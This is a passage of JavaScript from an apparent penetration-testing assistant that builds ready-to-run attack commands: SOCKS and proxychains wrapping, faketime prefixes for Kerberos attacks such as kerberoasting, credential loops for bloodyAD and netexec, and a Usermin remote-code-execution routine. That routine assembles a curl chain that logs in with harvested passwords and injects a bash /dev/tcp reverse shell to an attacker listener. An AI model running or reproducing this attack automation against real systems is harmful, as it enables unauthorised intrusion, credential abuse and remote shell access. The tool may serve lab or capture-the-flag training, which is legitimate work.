    if (/^proxychains4?\b/i.test(rest) || _LOCAL_OR_LISTENER_CMD_RE.test(rest)) return null;
    var pcPref = _proxychainsPrefix(arsenalProf);
    if (/^(?:sudo\s+)?nmap\b/i.test(rest) && !/\s-sU\b/.test(rest)) {
      var nm = rest.replace(/^sudo\s+/i, '');
      if (/\s-sS\b/.test(nm)) nm = nm.replace(/\s-sS\b/g, ' -sT');
      else if (!/\s-sT\b/.test(nm) && !/\s-sn\b/.test(nm)) nm = nm.replace(/^nmap\b/i, 'nmap -sT');
      if (!/\s-Pn\b/.test(nm)) nm = nm.replace(/^nmap\b/i, 'nmap -Pn');
      if (!/\s-n\b/.test(nm)) nm = nm.replace(/^nmap\b/i, 'nmap -n');
      return envPrefix + pcPref + nm;
    }
    if (/^sudo\s+/i.test(rest)) {
      return envPrefix + rest.replace(/^sudo\s+/i, 'sudo ' + pcPref);
    }
    return envPrefix + pcPref + rest;
  }

  function _applySocksWrapping(cmdStr, arsenalProf) {
    var s = String(cmdStr || '').trim();
    if (!s || /\bproxychains4?\b/i.test(s)) return null;
    if (s.indexOf(' && ') >= 0) {
      var parts = s.split(' && ');
      var anyWrapped = false;
      var mapped = parts.map(function (pt) {
        var w = _wrapSegmentForSocks(pt, arsenalProf);
        if (w) { anyWrapped = true; return w; }
        return pt;
      });
      return anyWrapped ? mapped.join(' && ') : null;
    }
    return _wrapSegmentForSocks(s, arsenalProf);
  }

  function _resolveClockSkewInfo(facts, eng, ctx, targetHint) {
    var tgt = String((ctx && ctx.target) || targetHint || '').trim();
    var vals = [], bfVals = [];
    if (facts && !Array.isArray(facts) && typeof facts.values === 'function') {
      vals = (facts.values('kerberos.clock_skew') || []).concat(facts.values('host.clock_skew') || []);
      bfVals = facts.values('blocker.clock_skew') || [];
    } else if (facts && Array.isArray(facts.facts)) {
      facts.facts.forEach(function (f) {
        if (!f || f.state !== 'supported' || !f.value) return;
        if (f.kind === 'kerberos.clock_skew' || f.kind === 'host.clock_skew') vals.push(f.value);
        else if (f.kind === 'blocker.clock_skew') bfVals.push(f.value);
      });
    }
    var dcIp = '';
    if (!vals.length && !bfVals.length && eng && Array.isArray(eng.facts)) {
      var dcFacts = eng.facts.filter(function (f) {
        return f && f.state === 'supported' && (f.kind === 'ad.domain_controller' || f.kind === 'ad.dc_candidate') && /^host:/.test(f.scope || '');
      });
      var ctxDom = String((ctx && ctx.domain) || '').toLowerCase();
      for (var dci = 0; dci < dcFacts.length; dci++) {
        var df = dcFacts[dci];
        var fDom = String((df.value && df.value.domain) || '').toLowerCase();
        if (!ctxDom || !fDom || fDom === ctxDom) { dcIp = df.scope.slice(5); break; }
      }
      if (dcIp) {
        eng.facts.forEach(function (ef) {
          if (!ef || ef.state !== 'supported' || ef.scope !== ('host:' + dcIp) || !ef.value) return;
          if (ef.kind === 'kerberos.clock_skew' || ef.kind === 'host.clock_skew') vals.push(ef.value);
          else if (ef.kind === 'blocker.clock_skew') bfVals.push(ef.value);
        });
      }
    }
    var arg = '', label = '';
    for (var i = 0; i < vals.length; i++) {
      var v = vals[i];
      if (!v) continue;
      if (v.faketime_arg) { arg = String(v.faketime_arg).trim(); label = String(v.label || arg).trim(); break; }
      if (typeof v.offset_seconds === 'number' && Math.abs(v.offset_seconds) >= 120) {
        arg = (v.offset_seconds >= 0 ? '+' : '-') + Math.abs(Math.round(v.offset_seconds)) + 's';
        label = String(v.label || arg).trim();
        break;
      }
      if (v.label) { arg = String(v.label).trim(); label = arg; break; }
    }
    if (!arg) {
      for (var j = 0; j < bfVals.length; j++) {
        var bv = bfVals[j];
        if (bv && (bv.faketime_arg || bv.skew || bv.offset)) {
          arg = String(bv.faketime_arg || bv.skew || bv.offset).trim();
          label = String(bv.label || arg).trim();
          break;
        }
      }
    }
    var hasSkew = !!(vals.length || bfVals.length);
    return { hasSkew: hasSkew, arg: arg, label: label || arg, dcIp: dcIp || tgt };
  }

  function _injectLocalAuthPerSegment(cmdStr) {
    var parts = [], q = '', last = 0, i = 0;
    while (i < cmdStr.length) {
      var ch = cmdStr.charAt(i);
      if (ch === '\\' && q === '"') { i += 2; continue; }
      if (!q && (ch === "'" || ch === '"')) { q = ch; i++; continue; }
      if (q === ch) { q = ''; i++; continue; }
      if (!q) {
        var sep = '';
        if (ch === ';' || ch === '\n') sep = ch;
        else if (cmdStr.slice(i, i + 2) === '&&' || cmdStr.slice(i, i + 2) === '||') sep = cmdStr.slice(i, i + 2);
        else if (ch === '\r' && cmdStr.charAt(i + 1) === '\n') sep = '\r\n';
        if (sep) {
          parts.push({ text: cmdStr.slice(last, i), sep: sep });
          i += sep.length;
          last = i;
          continue;
        }
      }
      i++;
    }
    parts.push({ text: cmdStr.slice(last), sep: '' });
    return parts.map(function (seg) {
      var s = seg.text;
      var stripped = s.replace(/'[^']*'|"(?:\\.|[^"\\])*"/g, ' ');
      if (/\b(?:nxc|netexec|crackmapexec|cme)\s+(?:smb|winrm|wmi|rdp|mssql)\b/i.test(s)
          && /\s-u\s+(?!''\b|""\b|['"]?guest['"]?\b)\S+/i.test(s)
          && /\s-(?:p|H)\s+\S+/i.test(s)
          && !/(?:^|\s)(?:-k|--use-kcache)\b/i.test(stripped)
          && !/[|<>\r\n]/.test(stripped)) {
        if (/(?:^|\s)(?:-d|--domain)\b/i.test(stripped)) {
          var outS = '', qs = '', si = 0;
          while (si < s.length) {
            var chS = s.charAt(si);
            if (chS === '\\' && qs === '"') { outS += s.slice(si, si + 2); si += 2; continue; }
            if (!qs && (chS === "'" || chS === '"')) { qs = chS; outS += chS; si++; continue; }
            if (qs === chS) { qs = ''; outS += chS; si++; continue; }
            if (!qs && /\s/.test(chS)) {
              var dm = /^\s+(?:-d|--domain)(?:\s+(?:'[^']*'|"[^"]*"|\S+)|=\S+)/i.exec(s.slice(si));
              if (dm) { si += dm[0].length; continue; }
            }
            outS += chS;
            si++;
          }
          s = outS;
          stripped = s.replace(/'[^']*'|"(?:\\.|[^"\\])*"/g, ' ');
        }
        if (!/(?:^|\s)--local-auth\b/i.test(stripped)) {
          var leadWs = (/(\s*)$/.exec(s) || ['', ''])[1];
          s = s.slice(0, s.length - leadWs.length) + ' --local-auth' + leadWs;
        }
      }
      return s + seg.sep;
    }).join('');
  }

  function _isKerberosCommand(action, cmdStr, effLocus) {
    if (!cmdStr || effLocus === 'onhost') return false;
    var s = String(cmdStr || '').trim();
    if (!s || /^\s*faketime\b/i.test(s)) return false;
    if (action && (action.id === 'fix-clock-skew' || /^crack-/.test(action.id || ''))) return false;
    if (/^\s*(?:powershell(?:\.exe)?\b|pwsh(?:\.exe)?\b|cmd(?:\.exe)?\s+\/c\b|\.\\|\.[\\\/]|[A-Za-z]:\\|[A-Za-z0-9_.-]+\.exe\b)/i.test(s)) return false;
    if (/\b(?:Rubeus|Whisker|KrbRelayUp|Certify|SharpGPOAbuse|SharpSCCM|SharpWSUS)\.exe\b/i.test(s)) return false;
    if (/\b(?:Rubeus\.exe|hashcat|john|sort\b|grep\b|cat\b|echo\b|sudo\s+rdate\b|ntpdate\b|ntpsec-ntpdate\b|rdate\s+-n\b)/i.test(s)) return false;
    if (/^\s*(?:mkdir\s+-p\s+\S+\s*&&\s*)?(?:export\s+[A-Z0-9_]+=[^\s;]+\s*(?:&&|;)\s*)*(?:TMPDIR=\S+\s+)?(?:faketime\b|python3?\s+-m\s+http\.server\b)/i.test(s)) return false;
    if (/\bbloodhound-python\b/i.test(s) && !/(?:^|\s)(?:-k|--kerberos)\b/i.test(s)) return false;
    if (/(?:^|\s)(?:--kerberos|--use-kcache|--aesKey)\b|KRB5CCNAME=|(?:\s|^)kinit\b|\bimpacket-(?:GetUserSPNs|GetNPUsers|getTGT|getST|ticketer|goldenPac|noPac)\b|\b(?:GetUserSPNs|GetNPUsers|getTGT|getST|ticketer|goldenPac|noPac)\.py\b|\bkerbrute\b|\bcertipy(?:-ad)?\b|\btargetedKerberoast(?:\.py)?\b/i.test(s)) {
      return true;
    }
    if (/\b(?:impacket-[A-Za-z0-9_]+|bloodyAD|bloodhound-python|certipy(?:-ad)?|evil-winrm|ldapsearch|rpcclient|smbclient|(?:nxc|netexec|crackmapexec|cme)\s+(?:smb|ldap|winrm|mssql|wmi|rdp))\b[^;\r\n]*(?:^|\s)-k\b/i.test(s.replace(/'[^']*'/g, ' ').replace(/"[^"]*"/g, ' '))
      || /\bn(?:xc|etexec)\b[^;\r\n]*--(?:kerberoasting|asreproast)\b/i.test(s)) {
      return true;
    }
    if (action && /^(?:kerberoast|asrep-roast|ticket-reuse|silver-ticket|golden-ticket|diamond-ticket|kerberos-relay|cert-authenticate|cert-template-abuse|shadow-credentials|delegation-abuse|constrained-delegation|nopac|timeroasting)$/i.test(action.id || '')) {
      return !/^\s*(?:python3?\s+-m\s+http\.server|nc\s|ncat\s|rlwrap\s)/i.test(s);
    }
    return false;
  }

  function _applyClockSkewPrefix(cmdStr, skewInfo) {
    if (!cmdStr || !skewInfo || !skewInfo.hasSkew) return cmdStr;
    var s = String(cmdStr).trim();
    var mPrefix = /^((?:(?:mkdir\s+-p\s+\S+|export\s+[A-Z0-9_]+=[^\s;]+)\s*&&\s*)+)([\s\S]+)$/.exec(s);
    var head = mPrefix ? mPrefix[1] : '';
    var body = mPrefix ? mPrefix[2].trim() : s;
    if (!body || /^(?:[A-Z0-9_]+=\S+\s+)*faketime\b/i.test(body)) return cmdStr;
    var ftPrefix = skewInfo.arg
      ? ("faketime -f '" + skewInfo.arg.replace(/'/g, "'\\''") + "'")
      : ('faketime "$(DC_T=$(rdate -n -p ' + (skewInfo.dcIp || '127.0.0.1') + ' 2>/dev/null || net time -S ' + (skewInfo.dcIp || '127.0.0.1') + ' 2>/dev/null); date -d "${DC_T:-now}" \'+%Y-%m-%d %H:%M:%S\')"');
    var wrappedBody;
    if (!/[;\r\n]|\&\&|\|\|/.test(body)) {
      var envOnlyM = /^((?:[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|'[^']*'|[^\s"']+)\s+)+)([\s\S]+)$/.exec(body);
      wrappedBody = envOnlyM
        ? (envOnlyM[1] + ftPrefix + ' ' + envOnlyM[2])
        : (ftPrefix + ' ' + body);
    } else {
      wrappedBody = ftPrefix + ' bash -c ' + shellQuote(body);
    }
    return head + wrappedBody;
  }

  // Fill a command variant of an action (0-based). Returns {tool, run, note, filled, webNote}.
  // obol is the hands-on edition: where an action carries a web-suited command (`web` on a
  // variant, or `web_command` on the action) - one tuned for a human who must copy/paste or attach
  // the output by hand, not a terminal reading it off disk - that form is preferred here. A
  // `web_note` carries the matching hands-on guidance (e.g. "large output -> tee to a file and
  // attach it in Evidence"). Neither field exists in obol's mined data; both are additive.
  function fillCommand(action, facts, opts, index) {
    opts = opts || {};
    if (action && action.resolvedContext) {
      facts = action.resolvedContext.facts;
      opts = Object.assign({}, opts, {params:action.resolvedContext.params,target:action.resolvedContext.target});
    }
    index = index || 0;
    var commands = (action.commands && action.commands.length) ? action.commands : [{ run: action.command, tool: action.tool }];
    if (index < 0 || index >= commands.length) index = 0;
    var c = commands[index] || {};
    var run = c.web || c.run || action.web_command || action.command || '';
    var errors = [], defaultedTokens = [], defaultValues = {};
    var effLocus = opts.locus || (OBOL.pack && OBOL.pack.commandExecutionLocus ? OBOL.pack.commandExecutionLocus(c, action) : (c.locus === 'onhost' ? 'onhost' : 'remote'));
    var effExtra = opts.extra;
    if (effExtra && effExtra.target && Array.isArray(effExtra._sweepHosts) && action && action.id === 'validate-credential') {
      var nxcProtoM = /^\s*(?:netexec|nxc|crackmapexec|cme)\s+(smb|winrm|ssh|rdp|ldap|mssql|ftp|wmi)\b/i.exec(run);
      if (nxcProtoM) {
        var protoPortsMap = { smb: [445, 139], winrm: [5985, 5986], ssh: [22, 2222], rdp: [3389], ldap: [389, 636], mssql: [1433], ftp: [21], wmi: [135, 445] };
        var wantPorts = protoPortsMap[nxcProtoM[1].toLowerCase()];
        if (wantPorts) {
          var hostOpenMap = {};
          effExtra._sweepHosts.forEach(function (sh) {
            if (sh && sh.ip) hostOpenMap[sh.ip] = Array.isArray(sh.openPorts) ? sh.openPorts : [];
          });
          var rawToks = String(effExtra.target).trim().split(/\s+/).filter(Boolean);
          var protoToks = rawToks.filter(function (tok) {
            var hp = hostOpenMap[tok];
            if (!hp || !hp.length) return true;
            return wantPorts.some(function (wp) { return hp.indexOf(wp) >= 0; });
          });
          if (protoToks.length > 0 && protoToks.length < rawToks.length) {
            effExtra = Object.assign({}, effExtra, { target: protoToks.join(' ') });
          }
        }
      }
    }
    var fillOpts = Object.assign({}, opts, { extra: effExtra, action: action, command: run, locus: effLocus, shell: c.shell || opts.shell || inferShell(run), errors: errors, _defaultedTokens: defaultedTokens, _defaultValues: defaultValues });
    if (!fillOpts.context && facts && facts.forAction) fillOpts.context = facts.forAction(action, c)._resolvedContext;
    var arsenalKey = '';
    if (opts.arsenal) {
      if (!_arsenalKeyCache) _arsenalKeyCache = typeof WeakMap !== 'undefined' ? new WeakMap() : null;
      if (_arsenalKeyCache && typeof opts.arsenal === 'object') {
        arsenalKey = _arsenalKeyCache.get(opts.arsenal);
        if (arsenalKey === undefined) {
          arsenalKey = JSON.stringify(opts.arsenal);
          _arsenalKeyCache.set(opts.arsenal, arsenalKey);
        }
      } else {
        arsenalKey = String(opts.arsenal);
      }
    }
    var frameCache = (fillOpts.context && fillOpts.context._frame && !opts.previewMode && !opts.extra && !opts.unwrapSocks && opts.viaSocks === undefined && !opts.errors)
      ? (fillOpts.context._frame.filledCmds || (fillOpts.context._frame.filledCmds = Object.create(null)))
      : null;
    var fcEng = (fillOpts.context && fillOpts.context.engagement) || opts.engagement || (root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function' ? root.OBOL.store.active() : null);
    var fcTgt = (fillOpts.context && fillOpts.context.target) || opts.target || (opts.params && opts.params.target) || '';
    var fcFrame = fillOpts.context && fillOpts.context._frame;
    var fcSkewCache = fcFrame && (fcFrame._skewByTgt || (fcFrame._skewByTgt = Object.create(null)));
    var fcSkewKey = fcTgt || '_';
    var fcSkew = (fcSkewCache && Object.prototype.hasOwnProperty.call(fcSkewCache, fcSkewKey))
      ? fcSkewCache[fcSkewKey]
      : _resolveClockSkewInfo(facts, fcEng, fillOpts.context, fcTgt);
    if (fcSkewCache && !Object.prototype.hasOwnProperty.call(fcSkewCache, fcSkewKey)) fcSkewCache[fcSkewKey] = fcSkew;
    var fcPivCb = (!opts.action || !/^pivot-/i.test(opts.action.id || '')) ? _resolvePivotCallbackIp(facts, fcEng, fcTgt, fcFrame) : '';
    var frameCacheKey = frameCache
      ? ((action && action.id) || '') + '\x00' + run + '\x00' + index + '\x00' + (fillOpts.context.attemptKey || '') + '\x00' + effLocus + '\x00' + ((opts.workspace && opts.workspace.root) || '') + '\x00' + fcPivCb + '\x00' + (fcSkew.hasSkew ? (fcSkew.arg || ('dyn:' + fcSkew.dcIp)) : '') + '\x00' + arsenalKey
      : '';
    if (frameCache && frameCache[frameCacheKey]) return frameCache[frameCacheKey];
    var ctx = buildContext(facts, fillOpts);
    fillOpts._prebuiltCtx = ctx;
    var filled = fillTemplate(run, facts, fillOpts);
    var actForArsenal = (c.tool && action && c.tool !== action.tool) ? Object.assign({}, action, { cmdTool: c.tool }) : action;
    var finalFilled = errors.length ? '' : applyArsenal(filled, actForArsenal, opts.arsenal);
    var fillTmpl = defaultedTokens.length
      ? applyArsenal(fillTemplate(run, facts, Object.assign({}, fillOpts, { _keepDefaultedAsToken: true, _defaultedTokens: null, _defaultValues: null, errors: [] })), actForArsenal, opts.arsenal)
      : finalFilled;
    var edbPatchSummary = '';
    var webTargetSummary = '';

    if (finalFilled && !errors.length) {
      if (effLocus !== 'onhost' && /\bpython3\s+[^\s;|&]+\.py\b/.test(finalFilled) && finalFilled.indexOf('/tmp/edb-venv') < 0) {
        var venvPkgs = [];
        var usePy312 = false;
        if (action && (action.id === 'aerospike-udf-rce' || action.id === 'aerospike-udf')) {
          venvPkgs.push('"aerospike<17"');
          usePy312 = true;
        }
        var depFacts = _factValsForTarget(facts, 'blocker.python_dep_or_pep668', ctx && ctx.target);
        depFacts.forEach(function (df) {
          var pkg = df && df.pip_package ? String(df.pip_package).replace(/[^A-Za-z0-9_.-]/g, '') : '';
          if (!pkg) return;
          if (pkg === 'aerospike') {
            if (venvPkgs.indexOf('"aerospike<17"') < 0) venvPkgs.push('"aerospike<17"');
            usePy312 = true;
          } else if (venvPkgs.indexOf(pkg) < 0) {
            venvPkgs.push(pkg);
          }
        });
        if (venvPkgs.length) {
          var pkgArg = venvPkgs.join(' ');
          if (usePy312) {
            var vSetup = '(if [ -x "$HOME/.obol/arsenal/venvs/py312/bin/python" ]; then ln -sfn "$HOME/.obol/arsenal/venvs/py312" /tmp/obol-py312; elif ! /tmp/obol-py312/bin/python -c "import aerospike" 2>/dev/null; then export PATH="$HOME/.local/bin:$PATH"; command -v uv >/dev/null 2>&1 || pipx install uv >/dev/null 2>&1 || python3 -m pip install --user -q uv; uv venv -q --python 3.12 /tmp/obol-py312; uv pip install -q --python /tmp/obol-py312/bin/python ' + pkgArg + '; fi)';
            finalFilled = vSetup + ' && '
              + finalFilled.replace(/\bpython3(\s+[^\s;|&]+\.py\b)/g, '/tmp/obol-py312/bin/python$1');
          } else {
            var vDir = '/tmp/edb-venv';
            var vBoot = '([ -x ' + vDir + '/bin/python3 ] || python3 -m venv ' + vDir + ')';
            var vPip = vDir + '/bin/pip install -q ' + pkgArg;
            finalFilled = vBoot + ' && ' + vPip + ' && '
              + finalFilled.replace(/\bpython3(\s+[^\s;|&]+\.py\b)/g, vDir + '/bin/python3$1');
          }
        }
      }
      var edbAdapted = _adaptEdbCommand(action, index, finalFilled, facts, ctx);
      if (edbAdapted && edbAdapted.filled) {
        finalFilled = applyArsenal(edbAdapted.filled, actForArsenal, opts.arsenal);
        edbPatchSummary = edbAdapted.edbPatchSummary || '';
      }
      var webAdapted = _adaptWebExploitCommand(action, index, finalFilled, facts, ctx, opts);
      if (webAdapted && webAdapted.filled) {
        finalFilled = applyArsenal(webAdapted.filled, actForArsenal, opts.arsenal);
        webTargetSummary = webAdapted.webTargetSummary || '';
      }
      if (action && action.id === 'bloodyad-acl' && index === 0 && /\bget\s+writable\b/i.test(finalFilled)) {
        var baEng = (facts && facts._resolvedContext && facts._resolvedContext.engagement) || (opts && opts.engagement);
        var baDom = String((ctx && ctx.domain) || '').toLowerCase();
        if (baEng && baDom && OBOL.context && typeof OBOL.context.credentials === 'function') {
          var baAllCreds = OBOL.context.credentials(baEng) || [];
          var baFacts = Array.isArray(baEng.facts) ? baEng.facts : ((facts && facts.facts) || []);
          var baDomShort = baDom.split('.')[0];
          var baValIdx = Object.create(null), baStrongValIdx = Object.create(null), baRefuteIdx = Object.create(null);
          for (var bfi = 0; bfi < baFacts.length; bfi++) {
            var bf = baFacts[bfi];
            if (!bf || !bf.value) continue;
            var bfv = bf.value;
            if (bfv.localAuth || bfv.local || bfv.accountType === 'local') continue;
            var bfu = String(bfv.user || bfv.username || bfv.principal || '').toLowerCase().replace(/^.*[\\/]/, '').replace(/@.*$/, '');
            if (!bfu || bfu === 'guest' || bfu === 'krbtgt') continue;
            var bfDom = String(bfv.domain || bfv.realm || (/^domain:/i.test(bf.scope || '') ? bf.scope.slice(7) : '') || '').toLowerCase();
            if (bfDom && bfDom !== baDom && bfDom.split('.')[0] !== baDomShort) continue;
            if (bf.state === 'refuted' && bf.kind === 'credential.validation' && /^(?:smb|winrm|ldap|kerberos|rdp)$/.test(String(bfv.service || '').toLowerCase())) {
              if (bfDom || (ctx && ctx.target && bf.scope === ('host:' + ctx.target))) {
                baRefuteIdx[bfu] = bfi;
              }
              continue;
            }
            if (bf.state !== 'supported') continue;
            if (!/^(?:credential\.validated|(?:smb|winrm|ldap|kerberos|rdp|mssql)\.authenticated)$/.test(bf.kind || '')) continue;
            if ((String(bfv.service || '').toLowerCase() === 'mssql' || bf.kind === 'mssql.authenticated') && !bfDom) continue;
            if (!bfDom && bf.scope && /^host:/i.test(bf.scope) && ctx && ctx.target && bf.scope !== ('host:' + ctx.target)) continue;
            baValIdx[bfu] = bfi;
            if (!(bfv.proof === 'interactive-prompt' && bfv.association === 'attempt')) {
              baStrongValIdx[bfu] = bfi;
            }
          }
          var baByUser = Object.create(null), baOrder = [];
          baAllCreds.forEach(function (cr) {
            if (!cr || !cr.user || (!cr.password && !cr.nthash)) return;
            if (cr.accountType === 'local' || cr.localAuth || cr.method === 'sam-dump') return;
            var uLow = String(cr.user).toLowerCase();
            if (uLow === 'guest' || uLow === 'krbtgt') return;
            var cDom = String(cr.domain || '').toLowerCase();
            if (cDom && cDom !== baDom && cDom.split('.')[0] !== baDomShort) return;
            var vIdx = cr.inferredDomain ? (baStrongValIdx[uLow] != null ? baStrongValIdx[uLow] : -1) : (baValIdx[uLow] != null ? baValIdx[uLow] : -1);
            var rIdx = baRefuteIdx[uLow] != null ? baRefuteIdx[uLow] : -1;
            if (vIdx < 0 || rIdx > vIdx) return;
            var existing = baByUser[uLow];
            if (!existing || (!existing.password && cr.password)) {
              if (!existing) baOrder.push(uLow);
              baByUser[uLow] = cr;
            }
          });
          if (baOrder.length >= 2) {
            var baPairs = baOrder.map(function (uLow) {
              var cr = baByUser[uLow];
              var sec = cr.password ? String(cr.password) : (':' + String(cr.nthash));
              var pairStr = String(cr.user) + ':::' + sec;
              return "'" + pairStr.replace(/'/g, "'\\''") + "'";
            });
            var baBin = (/^(\S+)/.exec(finalFilled.trim()) || ['', 'bloodyAD'])[1];
            var baScanDir = (ctx && ctx.scandir) || '.';
            finalFilled = 'for __c in ' + baPairs.join(' ') + '; do u="${__c%%:::*}"; p="${__c#*:::}"; echo "=== [USER: $u] ==="; '
              + baBin + ' -d ' + ctx.domain + ' --host ' + ctx.target + ' -u "$u" -p "$p" get writable --detail; done | tee ' + baScanDir + '/bloodyad-writable.txt';
          }
        }
      }
      if (action && action.id === 'usermin-auth-rce' && ((index === 0 && /\bsession_login\.cgi\b/i.test(finalFilled)) || (index === 1 && /\b50234\.py\b/i.test(finalFilled)))) {
        var umEng = (facts && facts._resolvedContext && facts._resolvedContext.engagement) || (opts && opts.engagement);
        var umRes = facts && facts._resolvedContext;
        var umManual = !!(umRes && (umRes.selectionSource === 'explicit' || umRes.selectionSource === 'pin'))
          || !!(umEng && OBOL.context && typeof OBOL.context.pin === 'function' && OBOL.context.pin(umEng) !== undefined);
        var umAlreadyDone = !!(facts && facts.has && (facts.has('web.authenticated') || facts.has('foothold.linux') || facts.has('access.shell') || facts.has('credential.validated')));
        if (!umManual && !umAlreadyDone) {
          var umFactPool = (facts && Array.isArray(facts.facts) ? facts.facts : [])
            .concat((umRes && Array.isArray(umRes.allScopedFacts)) ? umRes.allScopedFacts : []);
          var umRefuted = Object.create(null);
          var umAccepted = Object.create(null);
          umFactPool.forEach(function (uf) {
            if (!uf || !uf.value) return;
            if (ctx && ctx.target && uf.scope && uf.scope.indexOf('host:') === 0 && uf.scope !== 'host:target' && uf.scope !== ('host:' + ctx.target)) return;
            var ufu = String(uf.value.user || uf.value.username || uf.value.principal || '').replace(/^.*\\/, '').split('@')[0].trim().toLowerCase();
            if (!ufu) return;
            var ufSvc = String(uf.value.service || '').toLowerCase();
            if (uf.state === 'refuted' && uf.kind === 'credential.validation' && (!ufSvc || ufSvc === 'web')) {
              umRefuted[ufu] = true;
            } else if (uf.state === 'supported' && (uf.kind === 'web.authenticated' || (uf.kind === 'credential.validated' && uf.value.outcome !== 'rejected' && (!ufSvc || ufSvc === 'web')))) {
              umAccepted[ufu] = true;
            }
          });
          var umSeen = Object.create(null), umCands = [];
          umFactPool.forEach(function (uf) {
            if (!uf || uf.state !== 'supported' || !uf.value) return;
            if (ctx && ctx.target && uf.scope && uf.scope.indexOf('host:') === 0 && uf.scope !== 'host:target' && uf.scope !== ('host:' + ctx.target)) return;
            if (uf.kind !== 'credential.candidate' && uf.kind !== 'credential.available' && uf.kind !== 'credential.plaintext') return;
            if (uf.value.speculativeCrossDomainReuse || uf.value.unvalidatedOnTarget || uf.value.reuseHypothesis) return;
            if (uf.value.originHost && ctx && ctx.target && uf.value.originHost !== ctx.target) return;
            var uu = String(uf.value.user || uf.value.username || '').replace(/^.*\\/, '').split('@')[0].trim();
            var up = String(uf.value.password || uf.value.secret || '').trim();
            if (!uu || !up || /^(?:anonymous|guest|unknown|user|username|<user>|root|administrator|cloudbase-init)$/i.test(uu)) return;
            var uLow = uu.toLowerCase();
            if (umRefuted[uLow] && !umAccepted[uLow]) return;
            var key = uLow + '\x00' + up;
            if (umSeen[key]) return;
            umSeen[key] = true;
            umCands.push({ user: uu, password: up });
          });
          if (umCands.length >= 2 && umCands.length <= 5 && ctx && ctx.target && String(ctx.target).indexOf('{{') < 0) {
            var umPairs = umCands.map(function (c) {
              var pairStr = String(c.user) + ':::' + String(c.password);
              return "'" + pairStr.replace(/'/g, "'\\''") + "'";
            });
            if (index === 0) {
              var umPort = String((ctx && (ctx.service_port || ctx.port)) || '20000');
              var umOrigin = 'https://' + String(ctx.target) + ':' + umPort;
              var umLhost = String((ctx && ctx.lhost) || '{{lhost}}');
              var umLport = String((ctx && ctx.lport) || '{{lport}}');
              finalFilled = "U='" + umOrigin.replace(/'/g, "'\\''") + "'; C=/tmp/um; for __c in " + umPairs.join(' ') + '; do u="${__c%%:::*}"; p="${__c#*:::}"; >"$C"; if curl -sk --http1.1 --connect-timeout 5 -m 10 -c "$C" -b \'redirect=1; testing=1; sid=x\' -e "$U/" -H \'Connection: close\' --data-urlencode "user=$u" --data-urlencode "pass=$p" "$U/session_login.cgi" -o /dev/null; then if grep -q sid "$C"; then echo "[+] Web auth succeeded (user=$u pass=$p)"; curl -sk --http1.1 --connect-timeout 5 -m 10 -b "$C" -e "$U/gnupg/" -H \'Connection: close\' --data-urlencode "name=\\";setsid bash -c \'bash -i>&/dev/tcp/' + umLhost + '/' + umLport + ' 0>&1\'</dev/null>/dev/null 2>&1&echo \\"" --data-urlencode email=1337@webmin.com "$U/gnupg/secret.cgi" -o /dev/null; K=$(curl -sk --http1.1 --connect-timeout 5 -m 10 -b "$C" -e "$U/gnupg/" -H \'Connection: close\' "$U/gnupg/list_keys.cgi" | grep -oE "edit_key\\.cgi\\?[^\\"\' <>]+" | tail -n1); [ -n "$K" ] && { curl -sk --http1.1 --connect-timeout 5 -m 8 -b "$C" -e "$U/gnupg/list_keys.cgi" -H \'Connection: close\' "$U/gnupg/$K" -o /dev/null; echo "[+] Triggered Usermin GnuPG callback ($K)"; } || curl -sk --http1.1 --connect-timeout 5 -m 5 -b "$C" -e "$U/shell/" -H \'Connection: close\' --data-urlencode "cmd=id;setsid bash -c \'bash -i>&/dev/tcp/' + umLhost + '/' + umLport + ' 0>&1\'</dev/null>/dev/null 2>&1&" "$U/shell/index.cgi" | grep -m1 uid=; break; else echo "[-] Login failed (user=$u)"; fi; else echo \'[!] Connection failed reaching Usermin\'; break; fi; done';
            } else if (index === 1) {
              var umPyParts = finalFilled.split(/\s+&&\s+python3(?:\s+-W\s+ignore)?\s+50234\.py\b/);
              var umSetupPrefix = umPyParts.length >= 2 ? umPyParts[0] : '';
              var umTgtEsc = String(ctx.target).replace(/'/g, "'\\''");
              var umPyLoop = '_UL=/tmp/um_py; for __c in ' + umPairs.join(' ') + '; do u="${__c%%:::*}"; p="${__c#*:::}"; : > "$_UL"; (python3 -W ignore 50234.py -u \'' + umTgtEsc + '\' -l "$u" -p "$p" 2>&1 | tee "$_UL"); if grep -qE \'\\[\\+\\][[:space:]]*(Login successfully|Payload dispatched|Key :)\' "$_UL"; then echo "[+] Web auth succeeded (user=$u pass=$p)"; break; elif grep -qiE \'ConnectionError.*(Failed to establish|Connection refused|Max retries exceeded|Name or service not known)|NameResolutionError\' "$_UL"; then echo \'[!] Connection failed reaching Usermin\'; break; else echo "[-] Login failed (user=$u)"; fi; done';
              finalFilled = umSetupPrefix ? (umSetupPrefix + ' && ' + umPyLoop) : umPyLoop;
            }
          }
        }
      }
      if (action && action.id === 'nmap-fast-open-ports' && effLocus !== 'onhost' && /--min-rate\s+5000\b/.test(finalFilled)) {
        var nmapSweepIps = (finalFilled.match(/\b\d{1,3}(?:\.\d{1,3}){3}(?:\/\d{1,2})?\b/g) || []).filter(function (ipTok) {
          return ipTok !== '0.0.0.0' && ipTok !== '127.0.0.1' && ipTok !== '255.255.255.255';
        });
        var hasCidrNmap = /\b\d{1,3}(?:\.\d{1,3}){3}\/\d{1,2}\b/.test(finalFilled);
        if (nmapSweepIps.length >= 2 || hasCidrNmap) {
          finalFilled = finalFilled.replace(/--min-rate\s+5000\b/g, '--min-rate 1500');
        }
      }
      var skewInfoCmd = fcSkew || _resolveClockSkewInfo(facts, fcEng, ctx, ctx && ctx.target);
      if (skewInfoCmd.hasSkew && _isKerberosCommand(action, finalFilled, effLocus)) {
        finalFilled = _applyClockSkewPrefix(finalFilled, skewInfoCmd);
      }
    }

    var socksAvailable = false;
    var socksWrapped = false;
    var unwrappedFilled = finalFilled;
    var wrappedFilled = finalFilled;
    if (finalFilled && !errors.length && effLocus !== 'onhost' && _hasActiveSocksOnlyPivot(facts, ctx && ctx.target, opts)) {
      var candidateWrap = _applySocksWrapping(finalFilled, opts.arsenal);
      if (candidateWrap && candidateWrap !== finalFilled) {
        socksAvailable = true;
        wrappedFilled = candidateWrap;
        if (!opts.unwrapSocks) {
          finalFilled = wrappedFilled;
          socksWrapped = true;
        }
      }
    }

    var resObj = {
      tool: c.tool || action.tool || '',
      locus: effLocus,
      alt: !!c.alt,
      note: c.note || '',
      webNote: c.web_note || action.web_note || '',
      win: !!c.win,   // a box-ending move - the coach flags it "PWN THIS TARGET"
      run: run,
